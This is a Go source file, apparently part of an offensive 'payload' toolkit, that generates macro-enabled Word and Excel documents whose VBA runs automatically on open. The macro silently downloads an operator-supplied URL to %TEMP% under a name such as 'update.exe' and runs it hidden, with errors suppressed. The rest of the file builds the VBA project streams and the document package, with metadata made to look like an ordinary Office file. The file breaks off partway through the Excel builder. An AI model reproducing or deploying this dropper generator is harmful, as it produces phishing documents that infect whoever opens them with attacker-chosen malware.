package payload

// Macro-enabled Office document builder (macro loader).
//
// BuildMacroDocument emits a self-contained .docm (Word) or .xlsm (Excel)
// package whose VBA project runs on open (Document_Open / Workbook_Open),
// downloads the operator-supplied payload URL to %TEMP%, and launches it.
// The VBA project is generated from scratch: a minimal MS-CFB compound file
// (vbaProject.bin) with a source-only module stream, a dir stream, PROJECT,
// PROJECTwm and _VBA_PROJECT. Nothing is signed, persisted, or executed here.

import (
	"archive/zip"
	"bytes"
	"crypto/rand"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"html"
	"math/bits"
	"net/url"
	"strings"
	"time"
)

const (
	macroMaxURL   = 512
	macroMaxName  = 96
	macroMaxTitle = 128
)

// BuildMacroDocument builds a macro-enabled Word (.docm) or Excel (.xlsm)
// document. kind accepts docm/word and xlsm/excel (case-insensitive).
// payloadURL is the http(s) URL the macro downloads; payloadName is the file
// name written under %TEMP%; title is the visible document text.
func BuildMacroDocument(kind, payloadURL, payloadName, title string) ([]byte, error) {
	kind = strings.ToLower(strings.TrimSpace(kind))
	switch kind {
	case "docm", "word", "word_docm", "macro_docm":
		kind = "docm"
	case "xlsm", "excel", "excel_xlsm", "macro_xlsm":
		kind = "xlsm"
	default:
		return nil, fmt.Errorf("macro document kind must be docm or xlsm")
	}

	payloadURL = strings.TrimSpace(payloadURL)
	if payloadURL == "" {
		return nil, fmt.Errorf("url is required for macro documents")
	}
	if len(payloadURL) > macroMaxURL {
		return nil, fmt.Errorf("url is too long for a macro document (max %d bytes)", macroMaxURL)
	}
	for _, r := range payloadURL {
		if r < 0x21 || r > 0x7e || r == '"' {
			return nil, fmt.Errorf("url must be printable ASCII without quotes or whitespace")
		}
	}
	u, err := url.Parse(payloadURL)
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
		return nil, fmt.Errorf("url must be an absolute http(s) URL")
	}

	payloadName = strings.TrimSpace(payloadName)
	if payloadName == "" {
		payloadName = "update.exe"
	}
	if len(payloadName) > macroMaxName {
		return nil, fmt.Errorf("payload filename is too long (max %d bytes)", macroMaxName)
	}
	if payloadName == "." || payloadName == ".." || strings.ContainsAny(payloadName, `\/:*?"<>|`+"\r\n\x00") {
		return nil, fmt.Errorf("payload filename must be a plain file name without separators or reserved characters")
	}
	for _, r := range payloadName {
		if r < 0x20 || r > 0x7e {
			return nil, fmt.Errorf("payload filename must be printable ASCII")
		}
	}

	title = strings.TrimSpace(title)
	if title == "" {
		title = "Document"
	}
	if len(title) > macroMaxTitle || strings.ContainsAny(title, "\x00\r\n") {
		return nil, fmt.Errorf("title must be single-line and at most %d bytes", macroMaxTitle)
	}
	// The title is written verbatim into WordprocessingML / SpreadsheetML and
	// core.xml, so reject the C0 control characters XML 1.0 forbids (\t is the
	// only allowed one). Otherwise the generated .docm/.xlsm is rejected by
	// Office as a corrupt package.
	for _, r := range title {
		if r < 0x20 && r != '\t' || r == 0x7f {
			return nil, fmt.Errorf("title contains control characters that are not allowed in XML")
		}
		if r >= 0xD800 && r <= 0xDFFF || r == 0xFFFE || r == 0xFFFF {
			return nil, fmt.Errorf("title contains characters that are not allowed in XML")
		}
	}

	vbaBin, err := buildVBAProjectBin(kind, payloadURL, payloadName)
	if err != nil {
		return nil, err
	}
	if kind == "docm" {
		return buildDocmPackage(vbaBin, title)
	}
	return buildXlsmPackage(vbaBin, title)
}

// ── VBA project ────────────────────────────────────────────────────────────

type vbaModule struct {
	name       string
	streamName string
	source     string
	document   bool // true = document/class module (MODULETYPE 0x0022)
}

func vbaEscape(s string) string {
	return strings.ReplaceAll(s, `"`, `""`)
}

func wordMacroSource(payloadURL, payloadName string) string {
	u := vbaEscape(payloadURL)
	p := vbaEscape(payloadName)
	lines := []string{
		`Attribute VB_Name = "ThisDocument"`,
		`Attribute VB_Base = "1Normal.ThisDocument"`,
		`Attribute VB_GlobalNameSpace = False`,
		`Attribute VB_Creatable = False`,
		`Attribute VB_PredeclaredId = True`,
		`Attribute VB_Exposed = True`,
		`Attribute VB_TemplateDerived = False`,
		`Attribute VB_Customizable = True`,
		``,
		`Private Sub Document_Open()`,
		`    On Error Resume Next`,
		`    Dim u As String, p As String`,
		`    u = "` + u + `"`,
		`    p = Environ$("TEMP") & "\` + p + `"`,
		`    Dim h As Object`,
		`    Set h = CreateObject("MSXML2.XMLHTTP")`,
		`    If h Is Nothing Then Set h = CreateObject("WinHttp.WinHttpRequest.5.1")`,
		`    h.Open "GET", u, False`,
		`    h.Send`,
		`    If h.Status = 200 Then`,
		`        Dim s As Object`,
		`        Set s = CreateObject("ADODB.Stream")`,
		`        s.Type = 1`,
		`        s.Open`,
		`        s.Write h.responseBody`,
		`        s.SaveToFile p, 2`,
		`        s.Close`,
		`        CreateObject("WScript.Shell").Run p, 0, False`,
		`    End If`,
		`End Sub`,
	}
	return strings.Join(lines, "\r\n") + "\r\n"
}

func excelMacroSource(payloadURL, payloadName string) string {
	u := vbaEscape(payloadURL)
	p := vbaEscape(payloadName)
	lines := []string{
		`Attribute VB_Name = "ThisWorkbook"`,
		`Attribute VB_Base = "0{00020819-0000-0000-C000-000000000046}"`,
		`Attribute VB_GlobalNameSpace = False`,
		`Attribute VB_Creatable = False`,
		`Attribute VB_PredeclaredId = True`,
		`Attribute VB_Exposed = True`,
		`Attribute VB_TemplateDerived = False`,
		`Attribute VB_Customizable = True`,
		``,
		`Private Sub Workbook_Open()`,
		`    On Error Resume Next`,
		`    Dim u As String, p As String`,
		`    u = "` + u + `"`,
		`    p = Environ$("TEMP") & "\` + p + `"`,
		`    Dim h As Object`,
		`    Set h = CreateObject("MSXML2.XMLHTTP")`,
		`    If h Is Nothing Then Set h = CreateObject("WinHttp.WinHttpRequest.5.1")`,
		`    h.Open "GET", u, False`,
		`    h.Send`,
		`    If h.Status = 200 Then`,
		`        Dim s As Object`,
		`        Set s = CreateObject("ADODB.Stream")`,
		`        s.Type = 1`,
		`        s.Open`,
		`        s.Write h.responseBody`,
		`        s.SaveToFile p, 2`,
		`        s.Close`,
		`        CreateObject("WScript.Shell").Run p, 0, False`,
		`    End If`,
		`End Sub`,
	}
	return strings.Join(lines, "\r\n") + "\r\n"
}

func excelSheetSource() string {
	lines := []string{
		`Attribute VB_Name = "Sheet1"`,
		`Attribute VB_Base = "0{00020820-0000-0000-C000-000000000046}"`,
		`Attribute VB_GlobalNameSpace = False`,
		`Attribute VB_Creatable = False`,
		`Attribute VB_PredeclaredId = True`,
		`Attribute VB_Exposed = True`,
		`Attribute VB_TemplateDerived = False`,
		`Attribute VB_Customizable = True`,
	}
	return strings.Join(lines, "\r\n") + "\r\n"
}

func newProjectGUID() (string, error) {
	var b [16]byte
	if _, err := rand.Read(b[:]); err != nil {
		return "", fmt.Errorf("generate project id: %w", err)
	}
	b[6] = (b[6] & 0x0f) | 0x40
	b[8] = (b[8] & 0x3f) | 0x80
	return fmt.Sprintf("{%08X-%04X-%04X-%04X-%012X}",
		binary.BigEndian.Uint32(b[0:4]),
		binary.BigEndian.Uint16(b[4:6]),
		binary.BigEndian.Uint16(b[6:8]),
		binary.BigEndian.Uint16(b[8:10]),
		b[10:16]), nil
}

// ovbaEncrypt implements the MS-OVBA PROJECT-stream obfuscation (section
// 2.4.3). seed=0 keeps the output deterministic; the decoder accepts any seed.
func ovbaEncrypt(clsid string, data []byte, seed byte) []byte {
	version := byte(2)
	versionEnc := version ^ seed
	var projKey byte
	for i := 0; i < 38 && i < len(clsid); i++ {
		projKey += clsid[i]
	}
	projKeyEnc := projKey ^ seed
	unenc1 := projKey
	enc1 := projKeyEnc
	enc2 := versionEnc
	out := []byte{seed, versionEnc, projKeyEnc}
	ignoredLen := int((seed & 6) / 2)
	for i := 0; i < ignoredLen; i++ {
		temp := byte(0)
		byteEnc := temp ^ (unenc1 + enc2)
		out = append(out, byteEnc)
		enc2 = enc1
		enc1 = byteEnc
		unenc1 = temp
	}
	var lb [4]byte
	binary.LittleEndian.PutUint32(lb[:], uint32(len(data)))
	for i := 0; i < 4; i++ {
		byteEnc := lb[i] ^ (unenc1 + enc2)
		out = append(out, byteEnc)
		enc2 = enc1
		enc1 = byteEnc
		unenc1 = lb[i]
	}
	for _, d := range data {
		byteEnc := d ^ (unenc1 + enc2)
		out = append(out, byteEnc)
		enc2 = enc1
		enc1 = byteEnc
		unenc1 = d
	}
	return out
}

func ovbaHex(b []byte) string {
	return strings.ToUpper(hex.EncodeToString(b))
}

// ovbaCompressChunk encodes one decompressed chunk (<= 4096 bytes) as a
// token stream. It uses a greedy backward match within the chunk; literals
// and copy tokens are packed in groups of eight behind a flag byte.
func ovbaCompressChunk(chunk []byte) []byte {
	var out bytes.Buffer
	var flags byte
	var tokens []byte
	tokenCount := 0
	flush := func() {
		if tokenCount == 0 {
			return
		}
		out.WriteByte(flags)
		out.Write(tokens)
		flags = 0
		tokens = tokens[:0]
		tokenCount = 0
	}
	for i := 0; i < len(chunk); {
		bitCount := 4
		if i > 1 {
			if bc := bits.Len(uint(i - 1)); bc > bitCount {
				bitCount = bc
			}
		}
		if bitCount > 12 {
			bitCount = 12
		}
		lengthMask := uint16(0xFFFF >> bitCount)
		maxLen := int(lengthMask) + 3
		if maxLen > 4096 {
			maxLen = 4096
		}
		maxOffset := 1 << bitCount
		start := i - maxOffset
		if start < 0 {
			start = 0
		}
		bestLen, bestOff := 0, 0
		for j := i - 1; j >= start; j-- {
			l := 0
			for l < maxLen && i+l < len(chunk) && chunk[j+l] == chunk[i+l] {
				l++
			}
			if l > bestLen {
				bestLen, bestOff = l, i-j
				if bestLen == maxLen {
					break
				}
			}
		}
		if bestLen >= 3 {
			token := uint16(((bestOff - 1) << (16 - bitCount)) | ((bestLen - 3) & int(lengthMask)))
			flags |= 1 << uint(tokenCount)
			tokens = append(tokens, byte(token), byte(token>>8))
			tokenCount++
			i += bestLen
		} else {
			tokens = append(tokens, chunk[i])
			tokenCount++
			i++
		}
		if tokenCount == 8 {
			flush()
		}
	}
	flush()
	return out.Bytes()
}

// ovbaCompress wraps data in the MS-OVBA compressed container. Full 4096-byte
// chunks are emitted raw; the final short chunk is token-encoded. If a short
// final chunk cannot fit its token stream, it is padded with spaces to 4096
// and emitted raw (VBA ignores trailing whitespace).
func ovbaCompress(data []byte) []byte {
	var out bytes.Buffer
	out.WriteByte(0x01)
	for len(data) > 0 {
		n := len(data)
		if n > 4096 {
			n = 4096
		}
		chunk := data[:n]
		data = data[n:]
		if n == 4096 {
			header := uint16(0x3FFF) // raw, chunk size 4098
			_ = binary.Write(&out, binary.LittleEndian, header)
			out.Write(chunk)
			continue
		}
		tok := ovbaCompressChunk(chunk)
		if len(tok)+2 <= 4098 {
			header := uint16(((len(tok) + 2 - 3) & 0x0FFF) | 0x3000 | 0x8000)
			_ = binary.Write(&out, binary.LittleEndian, header)
			out.Write(tok)
		} else {
			padded := make([]byte, 4096)
			copy(padded, chunk)
			for i := len(chunk); i < 4096; i++ {
				padded[i] = ' '
			}
			header := uint16(0x3FFF)
			_ = binary.Write(&out, binary.LittleEndian, header)
			out.Write(padded)
		}
	}
	return out.Bytes()
}

// ovbaDecompress reverses ovbaCompress. It is used by tests and by callers
// that need to inspect a generated module stream.
func ovbaDecompress(data []byte) ([]byte, error) {
	if len(data) == 0 || data[0] != 0x01 {
		return nil, fmt.Errorf("ovba: bad compressed container signature")
	}
	var out []byte
	pos := 1
	for pos < len(data) {
		if pos+2 > len(data) {
			return nil, fmt.Errorf("ovba: truncated chunk header")
		}
		header := binary.LittleEndian.Uint16(data[pos:])
		pos += 2
		size := int(header&0x0FFF) + 3
		if (header>>12)&0x7 != 0x3 {
			return nil, fmt.Errorf("ovba: bad chunk signature")
		}
		chunkEnd := pos + size - 2
		if chunkEnd > len(data) {
			chunkEnd = len(data)
		}
		chunkStart := len(out)
		if header&0x8000 == 0 {
			if pos+4096 > len(data) {
				return nil, fmt.Errorf("ovba: truncated raw chunk")
			}
			out = append(out, data[pos:pos+4096]...)
			pos += 4096
			continue
		}
		for pos < chunkEnd {
			flags := data[pos]
			pos++
			for bit := 0; bit < 8 && pos < chunkEnd; bit++ {
				if flags&(1<<uint(bit)) == 0 {
					out = append(out, data[pos])
					pos++
					continue
				}
				if pos+2 > chunkEnd {
					return nil, fmt.Errorf("ovba: truncated copy token")
				}
				token := binary.LittleEndian.Uint16(data[pos:])
				pos += 2
				diff := len(out) - chunkStart
				bitCount := 4
				if diff > 1 {
					if bc := bits.Len(uint(diff - 1)); bc > bitCount {
						bitCount = bc
					}
				}
				if bitCount > 12 {
					bitCount = 12
				}
				lengthMask := uint16(0xFFFF >> bitCount)
				offsetMask := ^lengthMask
				length := int(token&lengthMask) + 3
				offset := int((token&offsetMask)>>(16-bitCount)) + 1
				src := len(out) - offset
				if src < chunkStart {
					return nil, fmt.Errorf("ovba: copy offset out of range")
				}
				for i := 0; i < length; i++ {
					out = append(out, out[src+i])
				}
			}
		}
		pos = chunkEnd
	}
	return out, nil
}

func dirRecord(id uint16, payload []byte) []byte {
	b := make([]byte, 6+len(payload))
	binary.LittleEndian.PutUint16(b[0:2], id)
	binary.LittleEndian.PutUint32(b[2:6], uint32(len(payload)))
	copy(b[6:], payload)
	return b
}

func dirU32(id uint16, v uint32) []byte {
	b := make([]byte, 10)
	binary.LittleEndian.PutUint16(b[0:2], id)
	binary.LittleEndian.PutUint32(b[2:6], 4)
	binary.LittleEndian.PutUint32(b[6:10], v)
	return b
}

func dirU16(id uint16, v uint16) []byte {
	b := make([]byte, 8)
	binary.LittleEndian.PutUint16(b[0:2], id)
	binary.LittleEndian.PutUint32(b[2:6], 2)
	binary.LittleEndian.PutUint16(b[6:8], v)
	return b
}

func dirNoSize(id uint16) []byte {
	b := make([]byte, 6)
	binary.LittleEndian.PutUint16(b[0:2], id)
	return b
}

func utf16le(s string) []byte {
	out := make([]byte, 0, len(s)*2)
	for _, r := range s {
		if r > 0xFFFF {
			r = '?'
		}
		out = append(out, byte(r), byte(r>>8))
	}
	return out
}

func buildDirStream(modules []vbaModule) []byte {
	var d bytes.Buffer
	d.Write(dirU32(0x0001, 3)) // PROJECTSYSKIND: Win64
	d.Write(dirU32(0x004A, 3)) // PROJECTCOMPATVERSION
	d.Write(dirU32(0x0002, 0x0409))
	d.Write(dirU32(0x0014, 0x0409))
	d.Write(dirU16(0x0003, 1252))
	d.Write(dirRecord(0x0004, []byte("VBAProject")))
	d.Write(dirRecord(0x0005, nil))
	d.Write(dirRecord(0x0040, nil))
	d.Write(dirRecord(0x0006, nil))
	d.Write(dirRecord(0x003D, nil))
	d.Write(dirU32(0x0007, 0))
	d.Write(dirU32(0x0008, 0))
	// PROJECTVERSION: Id + Reserved(4) + VersionMajor(4) + VersionMinor(2).
	pv := make([]byte, 12)
	binary.LittleEndian.PutUint16(pv[0:2], 0x0009)
	binary.LittleEndian.PutUint32(pv[2:6], 4)
	binary.LittleEndian.PutUint32(pv[6:10], 0x65BE0257)
	binary.LittleEndian.PutUint16(pv[10:12], 17)
	d.Write(pv)
	d.Write(dirRecord(0x000C, nil))
	d.Write(dirRecord(0x003C, nil))

	// stdole reference (always present on Windows).
	d.Write(dirRecord(0x0016, []byte("stdole")))
	d.Write(dirRecord(0x003E, utf16le("stdole")))
	libid := `*\G{00020430-0000-0000-C000-000000000046}#2.0#0#C:\Windows\System32\stdole2.tlb#OLE Automation`
	ref := make([]byte, 4+len(libid)+6)
	binary.LittleEndian.PutUint32(ref[0:4], uint32(len(libid)))
	copy(ref[4:], libid)
	d.Write(dirRecord(0x000D, ref))

	// PROJECTMODULES
	count := make([]byte, 2)
	binary.LittleEndian.PutUint16(count, uint16(len(modules)))
	d.Write(dirRecord(0x000F, count))
	d.Write(dirRecord(0x0013, []byte{0xFF, 0xFF}))
	for _, m := range modules {
		d.Write(dirRecord(0x0019, []byte(m.name)))
		d.Write(dirRecord(0x0047, utf16le(m.name)))
		d.Write(dirRecord(0x001A, []byte(m.streamName)))
		d.Write(dirRecord(0x0032, utf16le(m.streamName)))
		d.Write(dirRecord(0x001C, nil))
		d.Write(dirRecord(0x0048, nil))
		d.Write(dirU32(0x0031, 0)) // MODULEOFFSET = 0 (source-only stream)
		d.Write(dirU32(0x001E, 0))
		d.Write(dirU16(0x002C, 0xFFFF))
		if m.document {
			d.Write(dirNoSize(0x0022))
		} else {
			d.Write(dirNoSize(0x0021))
		}
		d.Write(dirNoSize(0x002B))
	}
	d.Write(dirRecord(0x0010, nil))
	return d.Bytes()
}

func buildProjectStream(projectID string, modules []vbaModule) []byte {
	cmg := ovbaHex(ovbaEncrypt(projectID, []byte{0, 0, 0, 0}, 0))
	dpb := ovbaHex(ovbaEncrypt(projectID, []byte{0}, 0))
	gc := ovbaHex(ovbaEncrypt(projectID, []byte{0xFF}, 0))
	var b strings.Builder
	fmt.Fprintf(&b, "ID=\"%s\"\r\n", projectID)
	for _, m := range modules {
		if m.document {
			fmt.Fprintf(&b, "Document=%s/&H00000000\r\n", m.name)
		} else {
			fmt.Fprintf(&b, "Module=%s\r\n", m.name)
		}
	}
	b.WriteString("Name=\"VBAProject\"\r\n")
	b.WriteString("HelpContextID=\"0\"\r\n")
	b.WriteString("VersionCompatible32=\"393222000\"\r\n")
	fmt.Fprintf(&b, "CMG=\"%s\"\r\n", cmg)
	fmt.Fprintf(&b, "DPB=\"%s\"\r\n", dpb)
	fmt.Fprintf(&b, "GC=\"%s\"\r\n", gc)
	b.WriteString("\r\n[Host Extender Info]\r\n")
	b.WriteString("&H00000001={3832D640-CF90-11CF-8E43-00A0C911005A};VBE;&H00000000\r\n")
	b.WriteString("\r\n[Workspace]\r\n")
	for _, m := range modules {
		fmt.Fprintf(&b, "%s=0, 0, 0, 0, C\r\n", m.name)
	}
	return []byte(b.String())
}

func buildProjectWmStream(modules []vbaModule) []byte {
	var b bytes.Buffer
	for _, m := range modules {
		b.WriteString(m.name)
		b.WriteByte(0)
		b.Write(utf16le(m.name))
		b.Write([]byte{0, 0})
	}
	b.Write([]byte{0, 0})
	return b.Bytes()
}

func buildVBAProjectBin(kind, payloadURL, payloadName string) ([]byte, error) {
	projectID, err := newProjectGUID()
	if err != nil {
		return nil, err
	}
	var modules []vbaModule
	if kind == "docm" {
		modules = []vbaModule{{
			name: "ThisDocument", streamName: "ThisDocument",
			source: wordMacroSource(payloadURL, payloadName), document: true,
		}}
	} else {
		modules = []vbaModule{
			{name: "ThisWorkbook", streamName: "ThisWorkbook", source: excelMacroSource(payloadURL, payloadName), document: true},
			{name: "Sheet1", streamName: "Sheet1", source: excelSheetSource(), document: true},
		}
	}

	dirStream := ovbaCompress(buildDirStream(modules))
	projectStream := buildProjectStream(projectID, modules)
	projectWm := buildProjectWmStream(modules)
	vbaProject := []byte{0xCC, 0x61, 0xFF, 0xFF, 0x00, 0x03, 0x00}

	vbaStorage := &cfbNode{name: "VBA", typ: 1}
	vbaStorage.children = append(vbaStorage.children,
		&cfbNode{name: "dir", typ: 2, data: dirStream},
		&cfbNode{name: "_VBA_PROJECT", typ: 2, data: vbaProject},
	)
	for _, m := range modules {
		src := []byte(m.source)
		vbaStorage.children = append(vbaStorage.children,
			&cfbNode{name: m.streamName, typ: 2, data: ovbaCompress(src)})
	}
	root := &cfbNode{name: "Root Entry", typ: 5}
	root.children = []*cfbNode{
		vbaStorage,
		{name: "PROJECT", typ: 2, data: projectStream},
		{name: "PROJECTwm", typ: 2, data: projectWm},
	}
	return buildCFB(root)
}

// ── OOXML packages ─────────────────────────────────────────────────────────

func xmlEscape(s string) string { return html.EscapeString(s) }

func addZipFile(zw *zip.Writer, name string, data []byte) error {
	h := &zip.FileHeader{Name: name, Method: zip.Deflate}
	h.Modified = time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	w, err := zw.CreateHeader(h)
	if err != nil {
		return err
	}
	_, err = w.Write(data)
	return err
}

func buildDocmPackage(vbaBin []byte, title string) ([]byte, error) {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	files := []struct {
		name string
		data string
	}{
		{"[Content_Types].xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
<Default Extension="xml" ContentType="application/xml"/>
<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>
<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>
<Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>
<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>
<Override PartName="/word/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.styles+xml"/>
<Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>
<Override PartName="/docProps/app.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/>
</Types>`},
		{"_rels/.rels", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/>
<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/extended-properties" Target="docProps/app.xml"/>
</Relationships>`},
		{"word/document.xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
<w:body><w:p><w:r><w:t>` + xmlEscape(title) + `</w:t></w:r></w:p>
<w:sectPr><w:pgSz w:w="11906" w:h="16838"/><w:pgMar w:top="1440" w:right="1440" w:bottom="1440" w:left="1440" w:header="720" w:footer="720" w:gutter="0"/></w:sectPr>
</w:body></w:document>`},
		{"word/_rels/document.xml.rels", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/vbaProject" Target="vbaProject.bin"/>
<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/settings" Target="settings.xml"/>
<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
</Relationships>`},
		{"word/settings.xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
<w:zoom w:percent="100"/><w:defaultTabStop w:val="720"/><w:characterSpacingControl w:val="doNotCompress"/><w:compat/>
</w:settings>`},
		{"word/styles.xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
<w:docDefaults><w:rPrDefault><w:rPr><w:rFonts w:ascii="Calibri" w:hAnsi="Calibri" w:eastAsia="SimSun" w:cs="Times New Roman"/><w:sz w:val="22"/></w:rPr></w:rPrDefault><w:pPrDefault/></w:docDefaults>
<w:style w:type="paragraph" w:default="1" w:styleId="Normal"><w:name w:val="Normal"/></w:style>
</w:styles>`},
		{"docProps/core.xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/" xmlns:dcmitype="http://purl.org/dc/dcmitype/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
<dc:title>` + xmlEscape(title) + `</dc:title><dc:creator>Microsoft Office User</dc:creator><cp:lastModifiedBy>Microsoft Office User</cp:lastModifiedBy>
<dcterms:created xsi:type="dcterms:W3CDTF">2026-01-01T00:00:00Z</dcterms:created><dcterms:modified xsi:type="dcterms:W3CDTF">2026-01-01T00:00:00Z</dcterms:modified>
</cp:coreProperties>`},
		{"docProps/app.xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties" xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">
<Application>Microsoft Office Word</Application><DocSecurity>0</DocSecurity><ScaleCrop>false</ScaleCrop><Company></Company><LinksUpToDate>false</LinksUpToDate><SharedDoc>false</SharedDoc><HyperlinksChanged>false</HyperlinksChanged><AppVersion>16.0000</AppVersion>
</Properties>`},
	}
	for _, f := range files {
		if err := addZipFile(zw, f.name, []byte(f.data)); err != nil {
			return nil, err
		}
	}
	if err := addZipFile(zw, "word/vbaProject.bin", vbaBin); err != nil {
		return nil, err
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

func buildXlsmPackage(vbaBin []byte, title string) ([]byte, error) {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	files := []struct {
		name string
		data string
	}{
		{"[Content_Types].xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
<Default Extension="xml" ContentType="application/xml"/>
<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>
<Override PartName="/xl/workbook.xml" ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/>
<Override PartName="/xl/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>
<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
<Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/>
<Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>
<Override PartName="/docProps/app.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/>
</Types>`},
		{"_rels/.rels", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>
<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/>
<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/extended-properties" Target="docProps/app.xml"/>
</Relationships>`},
		{"xl/workbook.xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
<sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets>
</workbook>`},
		{"xl/_rels/workbook.xml.rels", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>
<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/vbaProject" Target="vbaProject.bin"/>
</Relationships>`},
		{"xl/worksheets/sheet1.xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData/></worksheet>`},
		{"xl/styles.xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
<fonts count="1"><font><sz val="11"/><name val="Calibri"/></font></fonts>
<fills count="2"><fill><patternFill patternType="none"/></fill><fill><patternFill patternType="gray125"/></fill></fills>
<borders count="1"><border><left/><right/><top/><bottom/><diagonal/></border></borders>
<cellStyleXfs count="1"><xf numFmtId="0" fontId="0" fillId="0" borderId="0"/></cellStyleXfs>
<cellXfs count="1"><xf numFmtId="0" fontId="0" fillId="0" borderId="0" xfId="0"/></cellXfs>
<cellStyles count="1"><cellStyle name="Normal" xfId="0" builtinId="0"/></cellStyles>
</styleSheet>`},
		{"docProps/core.xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/" xmlns:dcmitype="http://purl.org/dc/dcmitype/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
<dc:title>` + xmlEscape(title) + `</dc:title><dc:creator>Microsoft Office User</dc:creator><cp:lastModifiedBy>Microsoft Office User</cp:lastModifiedBy>
<dcterms:created xsi:type="dcterms:W3CDTF">2026-01-01T00:00:00Z</dcterms:created><dcterms:modified xsi:type="dcterms:W3CDTF">2026-01-01T00:00:00Z</dcterms:modified>
</cp:coreProperties>`},
		{"docProps/app.xml", `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties" xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">
<Application>Microsoft Excel</Application><DocSecurity>0</DocSecurity><ScaleCrop>false</ScaleCrop><Company></Company><LinksUpToDate>false</LinksUpToDate><SharedDoc>false</SharedDoc><HyperlinksChanged>false</HyperlinksChanged><AppVersion>16.0300</AppVersion>
</Properties>`},
	}
